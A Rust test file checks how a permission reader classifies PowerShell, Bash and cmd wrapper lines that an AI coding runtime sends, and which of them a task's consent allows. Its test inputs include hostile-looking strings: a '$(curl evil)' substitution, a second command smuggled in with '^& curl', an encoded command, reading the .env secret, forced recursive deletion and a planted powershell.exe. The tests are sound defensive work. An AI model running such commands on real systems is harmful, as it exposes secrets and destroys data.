//! SECURITY + REGRESSION: shell wrappers are read as the command they run, in the native reader.
//!
//! codex-acp asks to run a command outside its sandbox as one line, its argv quoted the POSIX way
//! and no shell reported: `"C:\\Windows\\...\\powershell.exe" -Command '<script>'`. Python read
//! such a line as its script (round 2 E, `tests/test_shell_wrappers.py`); the native reader did
//! not: PowerShell reads `\\` inside double quotes literally, the program path then failed the
//! system-folder check, the two readings disagreed, and every command a run's consent covers --
//! `git switch -c pilot/units` on TEST, 2026-12-09 -- became an owner question.
//!
//! A wrapper is now read as its script only when Bash and PowerShell split the line into the same
//! system shell program, the same script and the same script shell; the script is classified
//! exactly as it would be on its own. Anything else stays "cannot read safely", and a shell that
//! is not the system's own is never unwrapped.

use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::Duration;

use mentis_record::pyjson::Py;
use mentis_record::write::{ActRecord, Writer, WriterConfig};
use mentis_server::mars::permissions::{
    Consent, LivePolicy, OperationEvidence, RunIdentity, SessionFacts, describe_request,
};
use serde_json::{Value, json};

const POWERSHELL: &str = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
const DEV: &[&str] = &["read", "edit", "test", "build", "run", "git"];

/// codex-acp 2.3.0's `shlexQuote` (Python's `_shlex_quote` port in tests/test_shell_wrappers.py):
/// each argv word quoted the POSIX way in chunks -- unquoted, '...' or "..." with `\` and `"`
/// escaped.
fn shlex_quote(value: &str) -> String {
    if value.is_empty() {
        return "''".into();
    }
    const UNQ: u8 = 1;
    const SQ: u8 = 2;
    const DQ: u8 = 4;
    let chars: Vec<char> = value.chars().collect();
    let mut out = String::new();
    let mut at = 0;
    while at < chars.len() {
        let start = at;
        let mut allowed = UNQ | SQ | DQ;
        if chars[at] == '^' {
            allowed = SQ;
            at += 1;
        }
        while at < chars.len() {
            let c = chars[at];
            let mut next = allowed;
            if !(c.is_ascii_alphanumeric() || "+-./:@]_".contains(c)) {
                next &= !UNQ;
            }
            if "'^\\".contains(c) {
                next &= !SQ;
            }
            if "`$!^".contains(c) {
                next &= !DQ;
            }
            if next == 0 {
                break;
            }
            allowed = next;
            at += 1;
        }
        let chunk: String = chars[start..at].iter().collect();
        if allowed & UNQ != 0 {
            out += &chunk;
        } else if allowed & SQ != 0 {
            out += &format!("'{chunk}'");
        } else {
            out += &format!("\"{}\"", chunk.replace('\\', "\\\\").replace('"', "\\\""));
        }
    }
    out
}

/// The line codex-acp sends to run `script` in Windows PowerShell.
fn codex_line(script: &str) -> String {
    [POWERSHELL, "-Command", script]
        .iter()
        .map(|word| shlex_quote(word))
        .collect::<Vec<_>>()
        .join(" ")
}

fn workspace() -> PathBuf {
    static NEXT: AtomicU64 = AtomicU64::new(0);
    let root = std::env::temp_dir().join(format!(
        "shell-wrappers-{}-{}",
        std::process::id(),
        NEXT.fetch_add(1, Ordering::Relaxed)
    ));
    let _ = std::fs::remove_dir_all(&root);
    std::fs::create_dir_all(root.join("repo").join(".git")).unwrap();
    std::fs::create_dir_all(root.join("repo").join("calc")).unwrap();
    std::fs::create_dir_all(root.join("outside")).unwrap();
    std::fs::write(root.join("repo").join("calc").join("stats.py"), "x = 1\n").unwrap();
    std::fs::write(root.join("repo").join(".env"), "SECRET=1\n").unwrap();
    root
}

fn consent(repo: &Path, categories: &[&str]) -> Consent {
    Consent {
        mode: "task".into(),
        workspaces: vec![repo.to_string_lossy().into_owned()],
        categories: categories.iter().map(|c| (*c).to_owned()).collect(),
        tools: Vec::new(),
        research: false,
    }
}

/// The runtime's startup environment as MARS declares it (`mars/tooling.startup_env`): here the
/// test process's own, as MARS's inherited layer gives a built-in runtime.
/// The runtime's home in these tests: its own folder, so the test workspaces (under the
/// temporary folder, itself inside the real home on Windows) are outside every home.
fn home() -> PathBuf {
    let home = std::env::temp_dir().join(format!("shell-wrappers-home-{}", std::process::id()));
    std::fs::create_dir_all(&home).unwrap();
    home
}

/// The runtime's startup environment as MARS declares it (`mars/tooling.startup_env`): its own
/// home, nothing that redirects startup code, the system's folders.
fn declared() -> Value {
    let home = home().to_string_lossy().into_owned();
    let system = |name: &str| std::env::var(name).map_or(Value::Null, Value::String);
    json!({"how": "declared", "vars": {
        "HOME": home, "USERPROFILE": home, "HOMEDRIVE": null, "HOMEPATH": null,
        "BASH_ENV": null, "ENV": null, "PSModulePath": null, "XDG_CONFIG_HOME": null,
        "XDG_DATA_HOME": null, "SystemRoot": system("SystemRoot"), "ProgramFiles": system("ProgramFiles")
    }})
}

/// A permission request as codex-acp sends it: shell and where it starts not reported.
fn codex(command: &str, repo: &Path) -> Value {
    json!({
        "tool_call": {"kind": "execute", "status": "pending", "title": "Run command",
                      "raw_input": {"command": command, "cwd": repo.to_string_lossy()}},
        "options": [{"optionId": "allow_once", "kind": "allow_once"},
                    {"optionId": "cancel", "kind": "reject_once"}],
        "shell": null, "shell_cwd": null, "startup_env": declared()
    })
}

/// The script as a runtime that reports its shell would send it.
fn direct(command: &str, repo: &Path, shell: &str) -> Value {
    let name = if shell == "powershell" { "PowerShell" } else { "Bash" };
    json!({
        "tool_call": {"kind": "execute", "title": command,
                      "raw_input": {"command": command, "cwd": repo.to_string_lossy()},
                      "_meta": {"mars/tool": {"name": name, "shell": shell}}},
        "options": [{"optionId": "allow_once", "kind": "allow_once"},
                    {"optionId": "cancel", "kind": "reject_once"}],
        "shell": shell, "shell_cwd": repo.to_string_lossy(), "startup_env": declared()
    })
}

fn read(request: &Value, repo: &Path, categories: &[&str]) -> OperationEvidence {
    describe_request(
        request,
        Some(repo),
        &repo.with_file_name("brain"),
        &consent(repo, categories),
    )
}

/// What a decision rests on: everything but how the question is worded.
fn seen(operation: &OperationEvidence) -> (String, bool, Vec<String>, Vec<String>, Vec<String>) {
    (
        operation.category.clone(),
        operation.within,
        operation.outside.clone(),
        operation.resources.clone(),
        operation.parts.clone(),
    )
}

fn unreadable(operation: &OperationEvidence) -> bool {
    operation.category == "other"
        && !operation.within
        && operation.summary.ends_with("cannot read safely")
}

#[test]
fn the_quoting_port_gives_the_strings_codex_sent() {
    // codex-fixture-narrow-ws (round 2 D) and TEST's S3 chain (2026-12-09), byte for byte
    assert_eq!(
        codex_line("git add calc/stats.py"),
        r#""C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -Command 'git add calc/stats.py'"#
    );
    assert_eq!(
        codex_line("git switch -c pilot/units"),
        r#""C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -Command 'git switch -c pilot/units'"#
    );
    assert_eq!(
        codex_line(r#"git add calc/stats.py; git commit -m "Fix mean: divide by the number of values""#),
        r#""C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -Command 'git add calc/stats.py; git commit -m "Fix mean: divide by the number of values"'"#
    );
}

#[test]
fn codex_escalations_are_read_as_their_script_exactly() {
    let root = workspace();
    let repo = root.join("repo");
    for script in [
        "git switch -c pilot/units",
        "git switch -c pilot/temperature",
        "git add calc/stats.py",
        r#"git add calc/stats.py; git commit -m "Fix mean: divide by the number of values""#,
        "git status --short",
        "python -m pytest -q tests",
        r#"curl.exe -sS -m 10 -o NUL -w "%{http_code}" https://example.com"#,
    ] {
        let line = codex_line(script);
        for categories in [DEV, &["read", "edit", "git"][..], &["read"][..]] {
            let wrapped = read(&codex(&line, &repo), &repo, categories);
            let alone = read(&direct(script, &repo, "powershell"), &repo, categories);
            assert!(!unreadable(&wrapped), "{line}: not read as its script");
            assert_eq!(seen(&wrapped), seen(&alone), "{line} under {categories:?}");
            assert_eq!(wrapped.command.as_deref(), Some(line.as_str()), "the question shows what runs");
        }
    }
    // the two blocked on TEST: an ordinary git operation in the workspace
    let switch = read(&codex(&codex_line("git switch -c pilot/units"), &repo), &repo, DEV);
    assert_eq!((switch.category.as_str(), switch.within), ("git", true));
    let _ = std::fs::remove_dir_all(root);
}

#[test]
fn a_script_codex_could_send_is_read_as_itself_or_not_at_all() {
    let root = workspace();
    let repo = root.join("repo");
    let outside = root.join("outside").to_string_lossy().replace('\\', "/");
    for script in [
        "git status --short",
        "python -m pytest -q -p no:cacheprovider",
        "npm install --offline --no-audit --no-fund",
        "Get-Content .env",
        "Remove-Item -Recurse -Force calc",
        "git push origin main",
        "git -c core.hooksPath=x commit -m y",
        r#"git add calc/stats.py; git commit -m "Fix: it's done""#,
        "Set-Location C:/x; git commit -m y",
        &format!("Set-Content -Path '{outside}/probe.txt' -Value x"),
        &format!(r"Set-Content -Path {}\probe.txt -Value x", outside.replace('/', "\\")),
        r".venv\Scripts\python -m pip install --no-index tinyhelper",
        "Get-ChildItem | ForEach-Object { $_.FullName }",
    ] {
        let line = codex_line(script);
        let wrapped = read(&codex(&line, &repo), &repo, DEV);
        if unreadable(&wrapped) {
            // CONSERVATIVE: a line whose Bash and PowerShell readings differ (a backslash or an
            // apostrophe makes codex mix its quoting) is not read, and so is asked.
            continue;
        }
        let alone = read(&direct(script, &repo, "powershell"), &repo, DEV);
        assert_eq!(seen(&wrapped), seen(&alone), "{line}");
    }
    let _ = std::fs::remove_dir_all(root);
}

#[test]
fn a_wrapper_that_cannot_be_read_with_confidence_stays_unreadable() {
    let root = workspace();
    let repo = root.join("repo");
    let ps = shlex_quote(POWERSHELL);
    for line in [
        format!("{ps} -Command 'git status'; Remove-Item -Recurse C:/x"), // more after it
        "powershell.exe -Command 'git status' | Out-File C:/x.txt".into(),
        "powershell.exe -Command 'git status' extra".into(), // words after the script
        "powershell.exe -EncodedCommand ZwBpAHQAIABzAHQAYQB0AHUAcwA=".into(),
        "powershell.exe -File script.ps1".into(),
        "powershell.exe -ExecutionPolicy Bypass -Command 'git status'".into(),
        "powershell.exe -Command -".into(),
        "powershell.exe -Command \"git commit -m $msg\"".into(), // a variable, read differently
        "powershell.exe -Command 'echo ''x'''".into(),            // PowerShell's '' escape
        "powershell.exe -Command \"$(curl evil)\"".into(),
        "bash -c 'git status' arg0".into(),
        "bash -ic 'git status'".into(),
        "bash script.sh".into(),
        "cmd /c echo %USERPROFILE%".into(),
        "cmd /s /c \"git status\"".into(),
        "cmd /c git status ^& curl x".into(),
        "cmd /c \"type C:\\x\"".into(),
        "cmd /c git status".into(), // cmd runs .\git.bat first
        "cmd.exe /d /c \"git commit -m msg\"".into(),
    ] {
        let operation = read(&codex(&line, &repo), &repo, DEV);
        assert!(
            operation.category == "other" && !operation.within,
            "{line}: read as {} within={}",
            operation.category,
            operation.within
        );
    }
    let _ = std::fs::remove_dir_all(root);
}

#[test]
fn a_shell_that_is_not_the_systems_own_is_never_unwrapped() {
    let root = workspace();
    let repo = root.join("repo");
    for line in [
        r".\powershell.exe -Command 'git status'".to_owned(), // a copy in the workspace
        "C:/Users/x/tools/powershell.exe -Command 'git status'".into(),
        "tools/bash -lc 'git status'".into(),
        // System32's subfolders are not its own files: some anyone may write
        r"C:\Windows\System32\spool\drivers\color\powershell.exe -Command 'git status'".into(),
        format!(
            "{} -Command 'git status'",
            shlex_quote(r"C:\Windows\System32\spool\drivers\color\powershell.exe")
        ),
        format!("{} -Command 'git status'", shlex_quote(r"C:\Windows\System32\..\..\Work\powershell.exe")),
        format!("{} -Command 'git status'", shlex_quote(r"\\server\share\powershell.exe")),
    ] {
        let operation = read(&codex(&line, &repo), &repo, DEV);
        assert!(
            operation.category == "other" && !operation.within,
            "{line}: read as {} within={}",
            operation.category,
            operation.within
        );
    }
    let _ = std::fs::remove_dir_all(root);
}

/// In a session whose shell is reported, a bare wrapper name is found by that shell's own search
/// (PATH; never the working directory in PowerShell), as every bare program the reader reads is.
#[test]
fn the_wrappers_a_reported_shell_runs_are_read_in_their_own_shell() {
    let root = workspace();
    let repo = root.join("repo");
    for (line, script, shell) in [
        ("powershell.exe -Command 'git status'", "git status", "powershell"),
        ("powershell -NoProfile -Command \"git status\"", "git status", "powershell"),
        ("pwsh -NoLogo -NoProfile -c 'Get-ChildItem'", "Get-ChildItem", "powershell"),
        ("'C:/Program Files/PowerShell/7/pwsh.exe' -Command 'git log -1'", "git log -1", "powershell"),
        ("bash -lc 'git status && ls'", "git status && ls", "bash"),
        ("/usr/bin/bash -c 'pytest -q'", "pytest -q", "bash"),
        ("bash --noprofile --norc -c 'git diff'", "git diff", "bash"),
    ] {
        let wrapped = read(&direct(line, &repo, "bash"), &repo, DEV);
        let alone = read(&direct(script, &repo, shell), &repo, DEV);
        assert!(!unreadable(&wrapped), "{line}");
        assert_eq!(seen(&wrapped), seen(&alone), "{line}");
    }
    let _ = std::fs::remove_dir_all(root);
}

/// SECURITY (CR9-2): a line the runtime starts itself (no shell reported) names its program for
/// the runtime's launcher, whose search may find a copy in the working directory first: only
/// the system shell by its absolute path is unwrapped; a bare name is asked.
#[test]
fn a_line_the_runtime_starts_itself_is_unwrapped_only_for_the_absolute_system_shell() {
    let root = workspace();
    let repo = root.join("repo");
    std::fs::write(repo.join("powershell.exe"), "planted").unwrap();
    for line in [
        "powershell.exe -Command 'git status'",
        "powershell -NoProfile -Command 'git status'",
        "pwsh -c 'git status'",
        "bash -lc 'git status'",
        "bash -c 'git switch -c pilot/units'",
    ] {
        let operation = read(&codex(line, &repo), &repo, DEV);
        assert!(unreadable(&operation), "{line}: read as {} within={}", operation.category, operation.within);
    }
    let absolute = read(&codex(&codex_line("git status"), &repo), &repo, DEV);
    assert_eq!((absolute.category.as_str(), absolute.within), ("read", true));
    let _ = std::fs::remove_dir_all(root);
}

/// SECURITY (CR9-1): the shell runs its startup files before the script. Where a workspace the
/// run may write holds them (a workspace that is the home folder or holds it, or holds the
/// PowerShell profile folders), the script is not all that runs, and the line is not read.
#[test]
fn a_wrapper_whose_startup_files_a_workspace_holds_is_not_read() {
    let home = home();
    // CR9-8: anywhere in the home (its own profile and module folders among them), the home,
    // and a folder holding it
    let inside = home.join(".local/share/powershell/Modules/WorkspaceModule");
    let projects = home.join("projects").join("repo");
    for folder in [&inside, &projects] {
        std::fs::create_dir_all(folder).unwrap();
    }
    for place in [home.clone(), home.parent().unwrap().to_path_buf(), inside, projects] {
        for (request, label) in [
            (codex(&codex_line("git status"), &place), "codex powershell"),
            (direct("bash -lc 'git status'", &place, "bash"), "bash -lc"),
            (direct("powershell.exe -Command 'git status'", &place, "bash"), "powershell from bash"),
        ] {
            let operation = read(&request, &place, DEV);
            assert!(
                operation.category == "other" && !operation.within,
                "{label} with workspace {}: read as {} within={}",
                place.display(),
                operation.category,
                operation.within
            );
        }
    }
    // the Documents folder holding the PowerShell profiles
    let documents = home.join("Documents");
    let line = codex(&codex_line("git status"), &documents);
    let operation = read(&line, &documents, DEV);
    assert!(operation.category == "other" && !operation.within, "Documents as the workspace");
}

/// SECURITY (CR9-3): `$PSHOME` is the program's own folder; a workspace there holds its
/// all-users profile, though it lies below the PowerShell folder rather than above it.
#[test]
fn a_workspace_at_the_programs_own_pshome_is_not_read() {
    let pshome = PathBuf::from("C:/Program Files/PowerShell/7");
    let line = "'C:/Program Files/PowerShell/7/pwsh.exe' -Command 'git status'";
    for request in [codex(line, &pshome), direct(line, &pshome, "bash")] {
        let operation = read(&request, &pshome, DEV);
        assert!(operation.category == "other" && !operation.within, "{request}");
    }
    let system = PathBuf::from("C:/Windows/System32/WindowsPowerShell/v1.0");
    let operation = read(&codex(&codex_line("git status"), &system), &system, DEV);
    assert!(operation.category == "other" && !operation.within, "System32 PSHOME as the workspace");
}

#[test]
fn a_wrapper_inside_a_wrapper_is_read_once_more_and_no_further() {
    let root = workspace();
    let repo = root.join("repo");
    let two = read(&codex(&codex_line("bash -lc \"git status\""), &repo), &repo, DEV);
    assert_eq!((two.category.as_str(), two.within), ("read", true));
    let three = read(&codex(&codex_line("bash -lc \"cmd /c git status\""), &repo), &repo, DEV);
    assert!(three.category == "other" && !three.within);
    let _ = std::fs::remove_dir_all(root);
}

// ---------------------------------------------------------------------------------------------
// The production callback, end to end: what a run's consent covers is allowed through the
// wrapper; what it does not is still asked (refused here: no owner answers within the wait).

fn repo_root() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("..").join("..")
}

fn python(script: &str, arg: &Path) -> String {
    let made = Command::new(
        std::env::var_os("MENTIS_PARITY_PYTHON").expect("MENTIS_PARITY_PYTHON names the corpus oracle"),
    )
    .current_dir(repo_root())
    .env("PYTHONPATH", repo_root())
    .env("PYTHONDONTWRITEBYTECODE", "1")
    .arg("-c")
    .arg(script)
    .arg(arg)
    .output()
    .unwrap();
    assert!(made.status.success(), "{}", String::from_utf8_lossy(&made.stderr));
    String::from_utf8(made.stdout).unwrap().trim().to_owned()
}

fn wire(command: &str, repo: &Path) -> Value {
    json!({
        "jsonrpc": "2.0", "id": 7, "method": "session/request_permission",
        "params": {
            "sessionId": "s-1",
            "toolCall": {"toolCallId": "call_1", "kind": "execute", "status": "pending",
                         "title": "Run command",
                         "rawInput": {"command": command, "cwd": repo.to_string_lossy()}},
            "options": [
                {"optionId": "allow_once", "name": "Yes, proceed", "kind": "allow_once"},
                {"optionId": "cancel", "name": "No", "kind": "reject_once"}
            ]
        }
    })
}

/// A Brain holding one run whose request consents `categories` in `repo` (the task's consent).
fn policy_for(root: &Path, repo: &Path, categories: &[&str], n: u32) -> (LivePolicy, Writer) {
    let brain = root.join(format!("brain-{n}"));
    python(
        "import sys\nfrom mentis.api import create_corpus\ncreate_corpus(sys.argv[1]).close()",
        &brain,
    );
    let owner = python(
        "import sys\nfrom mentis.api import open_corpus\nfrom mentis.worker import Surface\nc=open_corpus(sys.argv[1])\nprint(Surface(sys.argv[1], corpus=c).cv.create_participant('@Owner', about='the owner'))\nc.close()",
        &brain,
    );
    let (writer, _task) = Writer::open(&brain, WriterConfig::default()).unwrap();
    let run = RunIdentity {
        run: format!("opr-wrapper-run-{n}"),
        at: 1_796_100_000.0,
        actor: "ent-agent".into(),
        conversation: "ent-conversation".into(),
        turn: "ent-turn".into(),
        execution: format!("exe-wrapper-{n}"),
        runtime: "codex".into(),
    };
    let consent = mentis_record::pyjson::dict([
        ("mode", Py::str("task")),
        ("workspaces", Py::List(vec![Py::str(repo.to_string_lossy())])),
        ("categories", Py::List(categories.iter().map(|c| Py::str(*c)).collect())),
    ]);
    let mut detail = mentis_record::pyjson::dict([("expects", Py::str("result"))]);
    detail.set("consent", consent);
    writer
        .append_act(ActRecord {
            id: format!("opr-request-{n}"),
            at: run.at - 1.0,
            actor: owner,
            act: "expectation-recorded".into(),
            conversation: Some(run.conversation.clone()),
            turn: Some(run.turn.clone()),
            detail: Some(detail),
            ..ActRecord::default()
        })
        .unwrap();
    writer
        .append_act(ActRecord {
            id: run.run.clone(),
            at: run.at,
            actor: run.actor.clone(),
            act: "execution-started".into(),
            conversation: Some(run.conversation.clone()),
            turn: Some(run.turn.clone()),
            execution: Some(run.execution.clone()),
            runtime: Some(run.runtime.clone()),
            caused_by: Some(format!("opr-request-{n}")),
            detail: Some(mentis_record::pyjson::dict([(
                "workspace",
                Py::str(repo.to_string_lossy()),
            )])),
            ..ActRecord::default()
        })
        .unwrap();
    let policy =
        LivePolicy::new(writer.clone(), &brain, run, Some(repo), Duration::from_millis(300)).unwrap();
    (policy, writer)
}

/// As production asks: the runtime's message made into the reader's request by the session's
/// facts, from the tooling MARS reported when the session opened (here its startup environment).
fn answered(policy: &mut LivePolicy, command: &str, repo: &Path) -> bool {
    let reported = json!({"startup_env": declared()});
    let facts = SessionFacts::new(Some(&repo.to_string_lossy()), Some(&reported));
    policy.handle(&facts.request(&wire(command, repo))).result["outcome"]["optionId"] == "allow_once"
}

#[test]
fn the_production_callback_allows_what_the_consent_covers_and_asks_the_rest() {
    let root = workspace();
    let repo = root.join("repo");
    let outside = root.join("outside").to_string_lossy().replace('\\', "/");
    let (mut policy, writer) = policy_for(&root, &repo, DEV, 1);
    for script in [
        "git switch -c pilot/units",
        "git add calc/stats.py",
        r#"git add calc/stats.py; git commit -m "Fix mean: divide by the number of values""#,
        "git status --short",
    ] {
        assert!(answered(&mut policy, &codex_line(script), &repo), "{script} was not allowed");
    }
    for script in [
        r#"curl.exe -sS -m 10 -o NUL -w "%{http_code}" https://example.com"#, // network
        &format!("Set-Content -Path '{outside}/probe.txt' -Value x"),           // outside
        "Get-Content .env",                                                     // a secret
        "git push origin main",                                                 // reserved
        "Remove-Item -Recurse -Force C:/Windows/Temp/x",                        // outside
    ] {
        assert!(!answered(&mut policy, &codex_line(script), &repo), "{script} was allowed");
    }
    std::fs::write(repo.join("powershell.exe"), "planted").unwrap();
    for line in [
        "powershell.exe -EncodedCommand ZwBpAHQAIABzAHQAYQB0AHUAcwA=",
        "powershell.exe -Command \"git commit -m $msg\"",
        "cmd /c git status",
        r".\powershell.exe -Command 'git status'",
        "powershell.exe -Command 'git status'", // bare: the launcher may find the planted copy
        "bash -lc 'git status'",
    ] {
        assert!(!answered(&mut policy, line, &repo), "{line} was allowed");
    }
    // SECURITY (CR9-5): with no startup environment declared for the session (MARS did not
    // report it), the runtime's shell startup cannot be told: the wrapper is asked
    let undeclared = policy.handle(&SessionFacts::new(Some(&repo.to_string_lossy()), None)
        .request(&wire(&codex_line("git status --short"), &repo)));
    assert!(undeclared.result["outcome"]["optionId"] != "allow_once", "allowed with no startup_env");
    drop(policy);
    drop(writer);
    // a commit without the git category is still not the task's
    let (mut narrow, narrow_writer) = policy_for(&root, &repo, &["read", "edit"], 2);
    assert!(!answered(&mut narrow, &codex_line("git commit -m y"), &repo));
    assert!(!answered(&mut narrow, &codex_line("git switch -c pilot/units"), &repo));
    drop(narrow);
    drop(narrow_writer);
    let _ = std::fs::remove_dir_all(root);
}
